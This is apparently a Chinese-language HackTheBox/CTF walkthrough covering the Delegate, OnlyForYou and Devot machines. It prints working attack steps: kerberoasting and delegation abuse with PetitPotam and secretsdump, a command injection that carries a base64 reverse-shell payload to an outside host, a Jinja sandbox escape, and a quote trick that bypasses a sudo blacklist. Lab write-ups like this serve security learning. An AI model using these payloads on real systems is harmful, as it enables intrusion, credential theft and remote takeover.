SMB         10.129.234.69   445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:delegate.vl) (signing:True) (SMBv1:False)
```

smb和ldap都拒绝匿名查询 那我们使用kerbrute来进行用户名枚举

```
./kerbrute_linux_386 userenum --dc 10.129.234.69 -d delegate.vl /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

结果为

```
2026/03/16 13:28:11 >  [+] VALID USERNAME:       guest@delegate.vl
2026/03/16 13:28:43 >  [+] VALID USERNAME:       administrator@delegate.vl
```

查看smb共享的文件

```
┌──(kali㉿kali)-[~/Desktop/TOOLS]
└─$ smbclient -L //10.129.234.69 -U 'guest%'                        

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share 
        SYSVOL          Disk      Logon server share 
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.129.234.69 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

这里解释下

| **共享名**   | **类型** | **说明**     | **渗透意义**                                                 |
| ------------ | -------- | ------------ | ------------------------------------------------------------ |
| **ADMIN$**   | Disk     | 远程管理共享 | 只有管理员能进，普通用户或 Guest 进不去。                    |
| **C$**       | Disk     | C 盘根目录   | 同上，需要高权限。                                           |
| **IPC$**     | IPC      | 进程间通信   | 匿名连接的基础，不存文件，但可以用来枚举用户/组。            |
| **NETLOGON** | Disk     | 登录服务共享 | **重点！** 存放域登录脚本。有时管理员会把密码写在脚本里。    |
| **SYSVOL**   | Disk     | 组策略共享   | **核心重点！** 存放组策略（GPO）。这里可能存在含有密码的 `Groups.xml` 文件。 |

查看NETLOGON 和 SYSVOL目录

在NETLOGON下发现了users.bat

```
smbclient //10.129.234.69/NETLOGON -U 'guest%'
smb: \> ls
  .                                   D        0  Sat Aug 26 20:45:24 2023
  ..                                  D        0  Sat Aug 26 17:45:45 2023
  users.bat                           A      159  Sat Aug 26 20:54:29 2023

                4652287 blocks of size 4096. 1165832 blocks available
smb: \> get users.bat     
```

发现users.bat里给了重要的Administrator用户的密码 但是似乎是fileserver这台机器上的 并不是我现在这个

```bash
nxc smb 10.129.234.69 -u 'administrator' -p 'P4ssw0rd1#123' #失败
```

换成里面的用户名 连接成功

```bash
nxc smb 10.129.234.69 -u 'A.Briggs' -p 'P4ssw0rd1#123'
```

使用bloodhound收集域内信息

```bash
bloodhound-python -u A.Briggs -p 'P4ssw0rd1#123' -d delegate.vl -c all --zip -ns 10.129.234.69
```

显示有GenericWrite权限

![img](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/1688740789_64a823b58c501523cd85f.png)

这里用到的攻击手法是 **kerberoasting攻击**

添加 SPN（Service Principal Name）到 N.Thompson 账户

```bash
bloodyAD -d delegate.vl --dc-ip 10.129.234.69 -u 'A.Briggs' -p 'P4ssw0rd1#123' set object N.Thompson servicePrincipalName -v 'http/anything'
```

获取 TGS 票证

```bash
impacket-GetUserSPNs -dc-ip 10.129.234.69 -request -request-user N.Thompson delegate.vl/A.Briggs:'P4ssw0rd1#123'
或者
python targetedKerberoast.py -u a.briggs -p 'P4ssw0rd1#123' --request-user n.thompson -d delegate.vl
```

```
$krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl/N.Thompson*$e648b727e7f6aae9eb7744c4431a06b8$8f75c51218502de14fb4533d78c2656662a6ced46a5e888d48e2627e3766d3c90d989ec57b3e2b1284ec1c9775bc4a77588da07eaa96d1fb22d2cb66bdf0401dbb56efa9109909a97948a7755bd754c7a041aed7908cb7ece1429d34ad10363191f28db995b405eb0106b620aeca0d3d8b4f49a2722e3a0c2a6df3a3dbb677a8c599d879e6f5b564ba0287954a88ba4ce08b23622996c125dcbed3721e71d9d2e4f39de4a134b92a1cafeaf07242f1a95f0c1bf4e80ba5ba8fb1ffebb9d41488a80e2d7dc434ee9813f1061786c3fe8af553d4d98c2955296414f750ba559ecb5abf11e45b8865c61cef10a6dc4ddd1c29bb60dd00664ada426205ba4f83df86a2855bcda18972181192474f52315397ab9900d8b2bc92ee231c09a32e216bfefd00a37ae5a9ae1797b01e189b3cc7f5f0f518bba6416aa1d48b96d102feb79936a2bbc5354fce1376601ef842b79ffb4e5ee4e8189df9fd034f851aeb86f0271c64f92e58348891821e203261b9621af2b497aceff674a0b7d7fc9427a867c5cf4c7af9c4e1fc37a2ab9e8a7055b87178681a2584803cc89eb470a19d48593d4795177dbcffc5dbbb0c28d31176042858c25c2316c86f3963e93ffffde090b2bf7cb4e2a8d2a5591b7a1bb426c9b25748c5e449cbe51b009a4ba8650a32d26a78adb10e7892fecf3ff71006f5e2235237fac587f994fd678293598014ba6031fdea55db927d785bbfd16f4f5ea33c25a49cb44a3b882eca317f6c501dcd493c433e3395df1ce08b8da2adab68e9e4220e72ae1067cd170fb82d28413b03db1e97c70941843e094833ddffb84c90168047b6070f6fc9c4fdce19df8bceeffe89401e9518f79fc2ff43d3e00880ca3c12babc4bc1d0f904363077bfe75c9b28b08b879662e7a71280dc2ebe9f3716cd197dcb5323f14ac69c7afba102eed1cb59c350894a2347bdf6a34a6c20f57e823682b45a1217123a72f2d5815e3128cf06e4c2e93ac5d5b60bd162f6bfb22b924a0d253c13f67532b09941465184807e941c1dc25b8b984c786a1f09c902a0d515e517d1541e062fdd244dd6ef4d4df36ac2e173360b44775d7d89ed02eabd7cf445fd7f2f14577e256076b917fcfda1cee3c2251fa8bd3cbafcfcac6b60e545e7014ccb8f4502c5ee158ca23dd1f4142fb149ba79bd7f07205fc340eeec7ad0affa7c0f1a14d2cd1f124562d484c3559b0f36540959a01b3e35796a603645907b0bf846a964a880898ba33e4fa8adc5e292f7153fce9da5736aceac1f168d9f26f250c4a2583ffb9b76e21280423cb66720ade48143e303e47715c7ad7f9d8eb2986a3925465ec4cfef2ea8f99957dec05b2a5574de3ff7dc31c4052bbb36292d6153cdbd27dd565d2a7172df7e1023566b44b83bc3a34de2666b6f0890b6f483ced32bca468ca3aaa9f581551bc7d0406f2b9f8e
```

使用hashcat爆破明文密码

```
hashcat -m 13100 n_hash /usr/share/wordlists/rockyou.txt --force
```

`KALEB_2341`

```bash
evil-winrm -i 10.129.229.9 -u 'N.Thompson' -p 'KALEB_2341'
```

拿到shell

提权

执行whoami /priv

```
SeMachineAccountPrivilege     Add workstations to domain                                     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                                       Enabled
SeEnableDelegationPrivilege   Enable computer and user accounts to be trusted for delegation Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set                                 Enabled
```

创建用户

```bash
impacket-addcomputer -dc-ip 10.129.299.9 -computer-name pwn delegate.vl/N.Thompson:'KALEB_2341'
```

启动标志位

```
bloodyAD -u 'N.Thompson' -d 'delegate.vl' -p 'KALEB_2341' --host '10.129.299.9' add uac 'pwn$' -f TRUSTED_FOR_DELEGATION
```

添加dns

```bash
python3 dnstool.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -r pwn.delegate.vl -d 10.10.16.40 --action add 10.129.234.69
#前面是代理地址 后面是靶机ip
```

添加配置

```
bloodyAD -d delegate.vl --dc-ip 10.129.299.9 -u 'N.Thompson' -p 'KALEB_2341' get object 'pwn$' --attr 'servicePrincipalName'
```

计算hash

```bash
python3 -c 'import hashlib,binascii; print(binascii.hexlify(hashlib.new("md4", "P@ssword123!".encode("utf-16le")).digest()).decode())'
#c5f2d015f316018f6405522825689ffe
```

启动监听

```bash
python3 krbrelayx.py -hashes :c5f2d015f316018f6405522825689ffe
```

```
python3 PetitPotam.py -target-ip 10.129.229.9 -u 'pwn$' -p 'P@ssword123!' pwn dc1.delegate.vl
```

最后

```bash
KRB5CCNAME=DC1\$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache impacket-secretsdump -just-dc-user Administrator -k dc1.delegate.vl
```

拿到域控hash

连接shell

```bash
evil-winrm -i 10.129.234.69 -u Administrator -H c32198ceab4cc695e65045562aa3ee93
```

### HTB-**OnlyForYou**

fscan扫描

```
┌──(kali㉿kali)-[~/Desktop/TOOLS]
└─$ ./fscan -h 10.129.215.9  

   ___                              _    
  / _ \     ___  ___ _ __ __ _  ___| | __ 
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <    
\____/     |___/\___|_|  \__,_|\___|_|\_\   
                     fscan version: 1.8.4
start infoscan
10.129.215.9:80 open
10.129.215.9:22 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://10.129.215.9       code:301 len:178    title:301 Moved Permanently 跳转url: http://only4you.htb/
[*] WebTitle http://only4you.htb/      code:200 len:34125  title:Only4you
已完成 0/2 [-] ssh 10.129.215.9:22 root 123 ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 1/2 [-] ssh 10.129.215.9:22 root root#123 ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 1/2 [-] ssh 10.129.215.9:22 root 123qwe!@# ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 1/2 [-] ssh 10.129.215.9:22 root 1qaz2wsx ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 1/2 [-] ssh 10.129.215.9:22 root Aa123456 ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 1/2 [-] ssh 10.129.215.9:22 root Charge123 ssh: handshake failed: ssh: unable to authenticate, attempted methods [none password], no supported methods remain 
已完成 2/2
[*] 扫描结束,耗时: 7m3.764175921s
```

配置下这个ip的hosts

```
echo "10.129.215.9 only4you.htb" | sudo tee -a /etc/hosts
```

只有contact功能 没什么用

枚举一下子域名

```
wfuzz -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
      -u http://only4you.htb/ \
      -H "Host: FUZZ.only4you.htb" \
      --sc 200
```

找到一个beta域名 也给他配置一下hosts 

进入http://beta.only4you.htb/

可以下载下来一个beta网站的源码 着重是/download路由

```python
@app.route('/download', methods=['POST'])
def download():
    image = request.form['image']
    filename = posixpath.normpath(image) 
    if '..' in filename or filename.startswith('../'):
        flash('Hacking detected!', 'danger')
        return redirect('/list')
    if not os.path.isabs(filename):
        filename = os.path.join(app.config['LIST_FOLDER'], filename)
    try:
        if not os.path.isfile(filename):
            flash('Image doesn\'t exist!', 'danger')
            return redirect('/list')
    except (TypeError, ValueError):
        raise BadRequest()
    return send_file(filename, as_attachment=True)
```

**这里写的判断写的有问题，当输入的文件不包含..且是绝对路径的时候并且在服务器上真实存在的时候就会返回相应内容。**

在donwload目录下可以发现一个任意文件下载，不过你必须写的是绝对路径 测试下发现 看代码就知道是/list下会存在download操作

![image-20260408193603669](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20260408193603669.png)

成功下载 fuzz下 看哪些文件有具体回显

```python
import requests
from concurrent.futures import ThreadPoolExecutor

url = "http://beta.only4you.htb/download"
dict_file = "common-files.txt"
headers = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
    "Content-Type": "application/x-www-form-urlencoded",
    "Referer": "http://beta.only4you.htb/list"
}

def scan(item):
    idx, payload = item
    try:
        resp = requests.post(url, data={"image": payload}, headers=headers, allow_redirects=False, timeout=5)
        if resp.status_code == 200:
            print(f"[{idx}][!] {resp.status_code}: {payload}")
    except:
        pass

with open(dict_file, "r") as f:
    tasks = list(enumerate((line.strip() for line in f), 1))

# 开 50 个线程
with ThreadPoolExecutor(max_workers=50) as executor:
    executor.map(scan, tasks)
```

查看`/etc/nginx/sites-available/default` 可以看到网站的根路径

```
server {
    listen 80;
    return 301 http://only4you.htb$request_uri;
}

server {
	listen 80;
	server_name only4you.htb;

	location / {
                include proxy_params;
                proxy_pass http://unix:/var/www/only4you.htb/only4you.sock;
	}
}

server {
	listen 80;
	server_name beta.only4you.htb;

        location / {
                include proxy_params;
                proxy_pass http://unix:/var/www/beta.only4you.htb/beta.sock;
        }
}
```

尝试去读取源码 另外一个站的`/var/www/only4you.htb/app.py`

```python
from flask import Flask, render_template, request, flash, redirect
from form import sendmessage
import uuid

app = Flask(__name__)
app.secret_key = uuid.uuid4().hex

@app.route('/', methods=['GET', 'POST'])
def index():
    if request.method == 'POST':
        email = request.form['email']
        subject = request.form['subject']
        message = request.form['message']
        ip = request.remote_addr

        status = sendmessage(email, subject, message, ip)
        if status == 0:
            flash('Something went wrong!', 'danger')
        elif status == 1:
            flash('You are not authorized!', 'danger')
        else:
            flash('Your message was successfuly sent! We will reply as soon as possible.', 'success')
        return redirect('/#contact')
    else:
        return render_template('index.html')

@app.errorhandler(404)
def page_not_found(error):
    return render_template('404.html'), 404

@app.errorhandler(500)
def server_errorerror(error):
    return render_template('500.html'), 500

@app.errorhandler(400)
def bad_request(error):
    return render_template('400.html'), 400

@app.errorhandler(405)
def method_not_allowed(error):
    return render_template('405.html'), 405

if __name__ == '__main__':
    app.run(host='127.0.0.1', port=80, debug=False)
```

就是刚刚的源码 但是他引入了一个form 查看form.py

```python
import smtplib, re
from email.message import EmailMessage
from subprocess import PIPE, run
import ipaddress

def issecure(email, ip):
	if not re.match("([A-Za-z0-9]+[.-_])*[A-Za-z0-9]+@[A-Za-z0-9-]+(\.[A-Z|a-z]{2,})", email):
		return 0
	else:
		domain = email.split("@", 1)[1]
		result = run([f"dig txt {domain}"], shell=True, stdout=PIPE)
		output = result.stdout.decode('utf-8')
		if "v=spf1" not in output:
			return 1
		else:
			domains = []
			ips = []
			if "include:" in output:
				dms = ''.join(re.findall(r"include:.*\.[A-Z|a-z]{2,}", output)).split("include:")
				dms.pop(0)
				for domain in dms:
					domains.append(domain)
				while True:
					for domain in domains:
						result = run([f"dig txt {domain}"], shell=True, stdout=PIPE)
						output = result.stdout.decode('utf-8')
						if "include:" in output:
							dms = ''.join(re.findall(r"include:.*\.[A-Z|a-z]{2,}", output)).split("include:")
							domains.clear()
							for domain in dms:
								domains.append(domain)
						elif "ip4:" in output:
							ipaddresses = ''.join(re.findall(r"ip4:+[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+[/]?[0-9]{2}", output)).split("ip4:")
							ipaddresses.pop(0)
							for i in ipaddresses:
								ips.append(i)
						else:
							pass
					break
			elif "ip4" in output:
				ipaddresses = ''.join(re.findall(r"ip4:+[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+[/]?[0-9]{2}", output)).split("ip4:")
				ipaddresses.pop(0)
				for i in ipaddresses:
					ips.append(i)
			else:
				return 1
		for i in ips:
			if ip == i:
				return 2
			elif ipaddress.ip_address(ip) in ipaddress.ip_network(i):
				return 2
			else:
				return 1

def sendmessage(email, subject, message, ip):
	status = issecure(email, ip)
	if status == 2:
		msg = EmailMessage()
		msg['From'] = f'{email}'
		msg['To'] = 'info@only4you.htb'
		msg['Subject'] = f'{subject}'
		msg['Message'] = f'{message}'

		smtp = smtplib.SMTP(host='localhost', port=25)
		smtp.send_message(msg)
		smtp.quit()
		return status
	elif status == 1:
		return status
	else:
		return status
```

可以看到我们最初contact功能的源码，看下是否存在什么漏洞 存在着一个命令拼接

```python
import smtplib, re
from email.message import EmailMessage
from subprocess import PIPE, run
import ipaddress

def issecure(email, ip):
	if not re.match("([A-Za-z0-9]+[.-_])*[A-Za-z0-9]+@[A-Za-z0-9-]+(\.[A-Z|a-z]{2,})", email):
		return 0
	else:
		domain = email.split("@", 1)[1]
		result = run([f"dig txt {domain}"], shell=True, stdout=PIPE)
		output = result.stdout.decode('utf-8')
		if "v=spf1" not in output:
			return 1
		else:
			domains = []
			ips = []
			if "include:" in output:
				dms = ''.join(re.findall(r"include:.*\.[A-Z|a-z]{2,}", output)).split("include:")
				dms.pop(0)
				for domain in dms:
					domains.append(domain)
				while True:
					for domain in domains:
						result = run([f"dig txt {domain}"], shell=True, stdout=PIPE)
						output = result.stdout.decode('utf-8')
						if "include:" in output:
							dms = ''.join(re.findall(r"include:.*\.[A-Z|a-z]{2,}", output)).split("include:")
							domains.clear()
							for domain in dms:
								domains.append(domain)
						elif "ip4:" in output:
							ipaddresses = ''.join(re.findall(r"ip4:+[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+[/]?[0-9]{2}", output)).split("ip4:")
							ipaddresses.pop(0)
							for i in ipaddresses:
								ips.append(i)
						else:
							pass
					break
			elif "ip4" in output:
				ipaddresses = ''.join(re.findall(r"ip4:+[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+[/]?[0-9]{2}", output)).split("ip4:")
				ipaddresses.pop(0)
				for i in ipaddresses:
					ips.append(i)
			else:
				return 1
		for i in ips:
			if ip == i:
				return 2
			elif ipaddress.ip_address(ip) in ipaddress.ip_network(i):
				return 2
			else:
				return 1

def sendmessage(email, subject, message, ip):
	status = issecure(email, ip)
	if status == 2:
		msg = EmailMessage()
		msg['From'] = f'{email}'
		msg['To'] = 'info@only4you.htb'
		msg['Subject'] = f'{subject}'
		msg['Message'] = f'{message}'

		smtp = smtplib.SMTP(host='localhost', port=25)
		smtp.send_message(msg)
		smtp.quit()
		return status
	elif status == 1:
		return status
	else:
		return status
	
a = input("Enter your email address: ")
b = input("Enter the subject: ")
c = input("Enter the message: ")
d = input("Enter your IP address: ")
result = sendmessage(a, b, c, d)
if result == 2:
	print("Email sent successfully!")
elif result == 1:
	print("Email sent but not secure!")
else:
	print("Invalid email address!")
```

使用这个可以调试看是否存在命令注入

![image-20260409205851103](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20260409205851103.png)

确实存在，linux命令行里面分号即可执行后面的命令

在contact下面测试成功！！

![image-20260409205551385](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20260409205551385.png)

写一个反弹shell的命令

```
melo%40only4you.htb%3becho+L2Jpbi9zaCAtaSA%2bJiAvZGV2L3RjcC8xMC4xMC4xNi40MC80NDQ0IDA%2bJjEK+|base64+-d+|+bash
```

成功获取到shell

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

升级为交互式终端

使用linpeas.sh看到开了多个端口

![image-20260409211922550](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20260409211922550.png)

```
╔══════════╣ Active Ports
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#open-ports                                                                            
══╣ Active Ports (netstat)                                                                                                                                              
tcp        0      0 127.0.0.1:8001          0.0.0.0:*               LISTEN      -                                                                                       
tcp        0      0 127.0.0.1:33060         0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      1032/nginx: worker  
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:3000          0.0.0.0:*               LISTEN      -                   
tcp6       0      0 127.0.0.1:7687          :::*                    LISTEN      -                   
tcp6       0      0 127.0.0.1:7474          :::*                    LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN      -                   
```

发现内网上面部署了许多服务，直接使用chisel搭建一个隧道代理出来

```
./chisel server -p 1234 --reverse
./chisel client 10.10.16.40:1234 R:socks
```

### Devot

#### user

web界面 外网就是一个自定义的DEVOT 2.6.1 内部开发者平台

登录进去后输入项目地址和自定义名字后进入这个界面

![image-20261116203839209](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/posts/2026-11-16/3bbec3ecba763d955ae9.png)

在Import README处可以输入任意README URL 他会回显内容 漏洞点测试一下SSRF

`http://127.0.0.1:80/` 成功回显内容 说明内网可达 走ssrf的常规路径 先探测存活的端口 80 7311 8000 存活

http://127.0.0.1:7311/ 直接回显

```txt
devot-render 2.6.1
internal template service

GET  /healthz
GET  /render?template=<template>&context=<json>
POST /render
```

`http://127.0.0.1:7311/render?template={{7*7}}&context={"x":1}` 成功回显49 说明真实存在ssti注入

存在ssti的黑名单

```txt
{{lipsum.__globals__['os'].popen('ls').read()}}
template error: access to attribute '__globals__' of 'function' object is unsafe.
```

我尝试使用编码绕过限制

```
http://127.0.0.1:7311/render?template={{lipsum|attr("\x5f\x5f\x67\x6c\x6f\x62\x61\x6c\x73\x5f\x5f")|attr("\x5f\x5f\x67\x65\x74\x69\x74\x65\x6d\x5f\x5f")("os")|attr("popen")('ls /')|attr("read")()}}&context={"x":1}
```

发现是同样报错，说明沙箱限制并不是字符限制这么简单。经过测试后发现`__getattribute__`没有被ban

```python
{{lipsum.__getattribute__('__globals__')['__builtins__']['eval']("__import__('os').popen('id').read()")}}
```

成功执行命令，这样可以成功拿到user的shell

#### 补充

`__getattribute__`这个属性还出现在·replace绕过和·decode绕过(python2)中

```python
{{().__getattribute__('__claAss__'.replace("A","")).__bases__[0].__subclasses__()[376].__init__.__globals__['popen']('whoami').read()}}
{{().__getattribute__('X19jbGFzc19f'.decode('base64')).__base__.__subclasses__()[40]("/etc/passwd").read()}}
```

它是 Python 里所有属性访问的总入口

为什么前面globals不能用 但是后面加上`__getattribute__`就可以用呢 这是因为题目的沙箱只会对属性做检查，加上`__getattribute__`不触发黑名单是因为这里的globals是作为参数而不是属性。sandbox的源码是：

```python
# The sandbox is deliberately a denylist. It blocks the obvious attribute
# chains, but not the generic __getattribute__ escape hatch.
BLOCKED_ATTRIBUTES = frozenset(
    {
        "__class__", "__base__", "__bases__", "__mro__", "__subclasses__",
        "__globals__", "__builtins__", "__import__", "__init__",
        "__getattr__", "__func__", "__dict__", "__code__", "__closure__",
        "__reduce__", "__reduce_ex__", "__subclasshook__", "__init_subclass__",
        "popen", "system", "spawn", "exec", "eval", "compile", "open", "read",
        "write", "remove", "unlink", "rmdir", "listdir", "environ", "getenv",
        "os", "subprocess", "import_module", "load_module",
    }
)


class DevotSandbox(SandboxedEnvironment):
    def is_safe_attribute(self, obj, attr, value):
        return attr not in BLOCKED_ATTRIBUTES
```

is_safe_attribute方法

```
这个方法被用来判断是否允许访问对象的某个属性。
```

除了这个方法，你可能还会见到`is_safe_callable`

```
这个方法被用来判断是否允许调用对象上的某个方法或函数。
```

#### root

sudo -l

发现/usr/local/bin/devot-build是无密码root运行

```bash
~ $ cat /usr/local/bin/devot-build
#!/bin/sh
# Root-side preview build helper.
# The web tier invokes this through sudo; the manifest is written by devot.
set -eu

project=${1:-}
case "$project" in
    ""|*[!A-Za-z0-9_-]*) echo '{"ok":false,"error":"invalid project"}' >&2; exit 2 ;;
esac
[ "${#project}" -le 40 ] || { echo '{"ok":false,"error":"invalid project"}' >&2; exit 2; }

manifest="/var/lib/devot/builds/$project.json"
[ -r "$manifest" ] || { echo '{"ok":false,"error":"manifest missing"}' >&2; exit 3; }

token=$(cat /etc/devot/runner.token)
header=$(mktemp /tmp/devot-build.XXXXXX)
trap 'rm -f "$header"' EXIT
chmod 600 "$header"
printf 'Authorization: Bearer %s\n' "$token" > "$header"

rc=0
/usr/bin/curl -q -sS --unix-socket /run/devot/runner.sock \
    -H @"$header" \
    -H 'Content-Type: application/json' \
    --data-binary @"$manifest" \
    http://localhost/v1/jobs || rc=$?
rm -f "$header"
exit "$rc"
~ $
```

权限是

```bash
~ $ ls /usr/local/bin/devot-build -al
-rwxr-xr-x    1 root     root           889 Oct 19 13:36 /usr/local/bin/devot-build
```

这个脚本大概就是做了**以 root 身份，把 devot 写的文件转交给 root 服务**这个事情

按照脚本逻辑去写

```bash
vim /var/lib/devot/builds/pwn.json
sudo -n /usr/local/bin/devot-build pwn
```

json文件内容

```
{"project":"pwn","kind":"build","steps":[{"run":"id"},{"run":"cat /root/root.txt"}],"timeout":25}
```

回显是 step rejected by build policy 触发了黑名单 黑名单写在build_policy.py

```python
#!/usr/bin/env python3
"""Shared build policy for the Devot preview runner.

The web tier validates jobs before submitting them. The runner enforces the
same policy again because the Unix socket is a trust boundary.

This is a blacklist, not a sandbox: it is intentionally a small hurdle for the
challenge, not a security boundary.
"""

FORBIDDEN = (
    # file readers, copiers, and archive tools
    "cat", "tac", "head", "tail", "less", "more", "grep", "egrep", "fgrep",
    "sed", "awk", "cut", "tr", "sort", "uniq", "wc", "od", "xxd", "hexdump",
    "strings", "base64", "base32", "rev", "nl", "pr", "fold", "fmt", "expand",
    "unexpand", "comm", "join", "paste", "split", "csplit", "diff", "cmp",
    "patch", "tee", "cp", "mv", "ln", "install", "dd", "tar", "gzip",
    "gunzip", "zcat", "bzip2", "bzcat", "xz", "xzcat", "zstd", "unzip",
    "uuencode", "uudecode", "iconv", "recode", "openssl",
    # interpreters, wrappers, and network tools
    "sh", "bash", "ash", "dash", "zsh", "python", "python3", "perl", "ruby",
    "php", "node", "lua", "tclsh", "busybox", "env", "printenv", "xargs",
    "script", "expect", "nohup", "setsid", "timeout", "stdbuf", "unbuffer",
    "nice", "ionice", "taskset", "chrt", "flock", "time", "watch", "screen",
    "tmux", "eval", "exec", "command", "builtin", "source", "alias", "hash",
    "type", "set", "unset", "export", "declare", "typeset", "local", "let",
    "read", "mapfile", "readarray",
    "curl", "wget", "nc", "ncat", "socat", "ssh", "scp", "sftp", "telnet",
    "ftp", "tftp", "rsync", "ping", "arp", "dig", "host", "nslookup", "whois",
    # privilege, process, storage, and build tools
    "chmod", "chown", "chroot", "mount", "umount", "sudo", "su", "doas",
    "pkexec", "runuser", "newgrp", "rm", "rmdir", "mkfs", "fdisk", "parted",
    "insmod", "modprobe", "iptables", "nft", "systemctl", "service",
    "rc-service", "rc-update", "crontab", "at", "batch", "ps", "pstree",
    "pgrep", "pkill", "kill", "killall", "top", "free", "df", "du", "lsof",
    "fuser", "ss", "netstat", "ip", "ifconfig", "route", "uname", "whoami",
    "hostname", "uptime", "who", "last", "users", "groups", "getent", "ldd",
    "dmesg", "journalctl", "sysctl", "apk", "dpkg", "apt", "rpm", "git",
    "make", "gcc", "cc", "clang", "ld", "objcopy", "objdump", "readelf",
    "nm", "gdb", "strace", "ltrace", "perf", "tcpdump", "tshark", "nmap",
    "masscan", "sqlite3", "mysql", "psql", "mongo", "redis-cli",
    # path prefixes
    "/root", "/etc", "/home", "/var", "/opt", "/usr", "/bin", "/sbin",
    "/tmp", "/dev", "/run", "/proc", "/sys", "/boot", "/srv", "/mnt",
    "/media", "/lib", "/lib64",
    # secrets, flags, and common targets
    "root.txt", "flag", "shadow", "passwd", "id_rsa", "authorized_keys",
    "crontab", "cron.d", "sudoers",
    # shell syntax
    ";", "|", "&", "$", "`", "(", ")", "{", "}", "[", "]", "*", "?",
    "~", "#", "!", ">", "<", "=", "\\", "\n", "\r", "\t",
)


def check_step(step):
    if not isinstance(step, str):
        return False, "step must be a string"
    text = step.lower()
    for token in FORBIDDEN:
        if token in text:
            return False, token
    return True, None
```

引号直接绕过

```json
{"project":"pwn","kind":"build","steps":[{"run":"i\"\"d"},{"run":"c\"a\"t /ro\"o\"t/ro\"o\"t.txt"}],"timeout":25}
```



